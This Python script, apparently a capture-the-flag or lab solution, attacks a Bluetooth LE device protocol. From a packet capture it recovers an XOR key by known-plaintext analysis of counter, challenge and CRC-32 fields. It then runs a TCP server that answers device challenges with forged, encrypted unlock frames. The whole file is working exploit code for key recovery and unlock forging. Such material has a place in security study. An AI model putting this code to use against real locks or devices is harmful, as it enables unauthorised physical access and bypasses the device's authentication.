import socket
from scapy.all import *
from scapy.layers.bluetooth import ATT_Hdr
from scapy.layers.bluetooth4LE import BTLE

#function to compute the bitwise XOR
def xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))

#loading the capture
f = rdpcap("C:/Users/curre/Downloads/capture-6.pcap")

#grouping all BLE ATT packets by access address
dict_addr = {}

for pkt in f:
    if BTLE in pkt and ATT_Hdr in pkt and pkt[BTLE].access_addr not in dict_addr:
        dict_addr[pkt[BTLE].access_addr] = [pkt]
    elif BTLE in pkt and ATT_Hdr in pkt and pkt[BTLE].access_addr in dict_addr:
        dict_addr[pkt[BTLE].access_addr].append(pkt)

#extracting known plaintext and ciphertext fields from a complete session
for d in dict_addr:
    counter = None
    write_data = None
    challenge = None
    status_data = None
    cmd_handle = None

    for i in range(len(dict_addr[d])):
        payload = dict_addr[d][i][ATT_Hdr].payload

        if payload.name == "Read Response":
            counter = payload.value
        elif payload.name == "Write Request":
            write_data = payload.data
            cmd_handle = payload.gatt_handle
        elif payload.name == "Handle Value Notification":

            if len(payload.value) == 4:
                challenge = payload.value
            elif len(payload.value) == 11:
                status_data = payload.value

    if counter and write_data and challenge and status_data:
        break

#recovering the key
counter = (int.from_bytes(counter, "little") + 1).to_bytes(2, "little")

k_0 = bytes([status_data[0] ^ 0x00])

k_counter = xor_bytes(write_data[1:3], counter)

k_challenge = xor_bytes(write_data[3:7], challenge)

k_07 = k_0 + k_counter + k_challenge
K_07 = xor_bytes(write_data[:7], k_07)
crc = zlib.crc32(K_07).to_bytes(4, "little")
k_crc = xor_bytes(write_data[7:11], crc)

key = k_07 + k_crc

#verifying the recovered key by decrypting all Write Requests
for d in dict_addr:
    for i in range(len(dict_addr[d])):
        payload = dict_addr[d][i][ATT_Hdr].payload
        if payload.name == "Write Request":
            dec = xor_bytes(payload.data, key)
            op = dec[0]
            cnt = int.from_bytes(dec[1:3], "little")
            #checking the CRC-32
            check_crc = (dec[7:11] == zlib.crc32(dec[:7]).to_bytes(4, "little"))
            print(f"Sessione: {hex(d)} opcode: {hex(op)} counter: {cnt} CRC valido: {check_crc}")


op = 0x01

#setting TCP server
bind_ip = "0.0.0.0"
bind_port = 9101

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind((bind_ip, bind_port))

server.listen()

#handling incoming client requests
def handle_client(client_socket):
    global cnt

    buffer = ""

    while True:
        #reading data until a complete command is buffered
        if buffer == "" or ("\n" not in buffer):

            request = client_socket.recv(1024)

            if request == b"":
                break

            buffer += request.decode("utf-8")

        if "\n" in buffer:

            ind = buffer.index("\n")
            c = buffer[:ind]

            #building, XOR-encrypting, and sending the unlock frame
            if "NOTIFY 0x" in c:
                cnt = cnt + 1
                _, handle, challenge = c.split()
                part_message = op.to_bytes(1, "little") + cnt.to_bytes(2, "little") + bytes.fromhex(challenge)
                crc32 = zlib.crc32(part_message).to_bytes(4, "little")
                message = part_message + crc32

                message_enc = xor_bytes(message, key)
                response = f"WRITE 0x2d {message_enc.hex()}\n"
                client_socket.sendall(response.encode("utf-8"))

            buffer = buffer[ind+1:]

    client_socket.close()

while True:
    #accepting incoming client connection
    client, addr = server.accept()
    print(f"[+] Accepted connection from: {addr[0]}:{addr[1]}")

    client_handler = threading.Thread(target=handle_client, args=(client,))
    client_handler.start()
